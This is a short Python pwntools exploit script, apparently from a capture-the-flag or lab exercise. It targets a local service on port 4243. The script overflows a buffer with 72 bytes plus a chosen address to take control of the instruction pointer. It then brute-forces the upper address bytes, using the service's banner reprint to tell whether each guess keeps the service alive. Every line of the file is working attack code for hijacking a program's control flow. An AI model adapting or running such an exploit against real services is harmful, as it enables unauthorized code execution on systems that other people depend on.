#!/usr/bin/env python3
# Full-control RIP test (no terminator): 72 'A' + p64(G) sets RIP=G exactly.
# Robust oracle: banner reprint AND loop stays stable for 2 more normal inputs.
from pwn import *
context.log_level="error"
H,P,OFF="127.0.0.1",4243,72
def stable(G):
    try: r=remote(H,P)
    except: return False
    try:
        try: r.recv(timeout=0.35)
        except: pass
        r.send(b"A"*OFF+p64(G))
        d=r.recv(timeout=0.4)
        if b"unauthorized" not in d: return False
        for _ in range(2):            # loop must keep working normally
            r.send(b"x")
            d=r.recv(timeout=0.4)
            if b"unauthorized" not in d: return False
        return True
    except Exception: return False
    finally:
        try: r.close()
        except: pass
def robust(G, n=3):
    return all(stable(G) for _ in range(n))
LOW = 0x0ac4f9cd00     # b0..b4 = 00 cd f9 c4 0a  (low40, solid-ish)
print("[*] sweeping b5 with b4=0x0a ...")
hits=[]
for b5 in range(0x00,0x80):
    G = (b5<<40) | LOW
    if robust(G):
        hits.append(G); print("   HIT b5=0x%02x  RIP=0x%012x"%(b5,G)); sys.stdout.flush()
print("b5 hits:", [hex(h) for h in hits])
if not hits:
    print("[*] none with b4=0x0a; sweeping b4 x b5 (canonical) ...")
    for b4 in range(0x100):
        for b5 in range(0x00,0x80):
            G=(b5<<40)|(b4<<32)|0xc4f9cd00
            if robust(G,2):
                print("   HIT b4=0x%02x b5=0x%02x RIP=0x%012x"%(b4,b5,G)); sys.stdout.flush()
    print("done wide sweep")
